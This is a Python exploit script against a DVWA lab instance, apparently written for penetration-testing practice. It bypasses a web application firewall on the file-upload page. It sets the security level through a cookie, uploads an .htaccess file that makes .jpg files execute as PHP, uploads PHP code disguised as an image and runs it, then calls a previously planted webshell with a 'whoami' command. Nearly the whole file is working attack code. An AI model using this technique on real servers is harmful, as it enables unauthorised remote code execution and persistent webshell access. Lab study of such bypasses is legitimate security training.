#!/usr/bin/env python3
"""DVWA upload WAF bypass: .htaccess + PHP-in-JPG (security=low).

Direct .php uploads are blocked by the WAF on this instance, but:
  1) uploading .htaccess (AddType application/x-httpd-php .jpg) is allowed;
  2) uploading a .jpg that contains PHP code is allowed;
  3) the .jpg is then executed as PHP.

Outputs: report/dvwa_upload_htaccess_output.txt
"""
import http.cookiejar
import random
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_htaccess_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_file(url, filename, content, ctype="application/octet-stream"):
    boundary = "----dvwaHtaccessBoundary5a2f"
    body = b"".join([
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode(),
        f"Content-Type: {ctype}\r\n\r\n".encode(),
        content,
        b"\r\n",
        f"--{boundary}\r\n".encode(),
        b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n',
        f"--{boundary}--\r\n".encode(),
    ])
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def main():
    lines = []

    # login + security=low
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    # set security=low directly via cookie (the security.php POST is WAF-blocked)
    cookie = http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    )
    cj.set_cookie(cookie)

    up = BASE + "/dvwa/vulnerabilities/upload/"
    base = BASE + "/dvwa/hackable/uploads/"

    # 1) allow .jpg to be parsed as PHP
    st, body = post_file(up, ".htaccess",
                         b"AddType application/x-httpd-php .jpg\n", "text/plain")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload .htaccess        HTTP {st} {'OK' if ok else 'FAIL/EXISTS (continuing)'}")
    if b"Request blocked" in body:
        lines[-1] += " WAF-BLOCKED"

    # 2) PHP inside a .jpg (unique name to avoid collisions)
    img = "pocimg" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5)) + ".jpg"
    st, body = post_file(up, img,
                         b'<?php echo "HTACCESS_OK_".php_uname(); ?>', "image/jpeg")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {img:20} HTTP {st} {'OK' if ok else 'FAIL'}")
    if b"Request blocked" in body:
        lines[-1] += " WAF-BLOCKED"

    # 3) execute .jpg as PHP
    st, body = get(base + img)
    lines.append(f"exec   {img:20} HTTP {st} {body.decode('utf-8', 'replace')[:120]}")

    # 4) previously uploaded webshell (persistence)
    st, body = get(base + "wsh.php?c=whoami")
    lines.append(f"exec   wsh.php?c=whoami HTTP {st} {body.decode('utf-8', 'replace')[:120]}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA .htaccess upload bypass\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()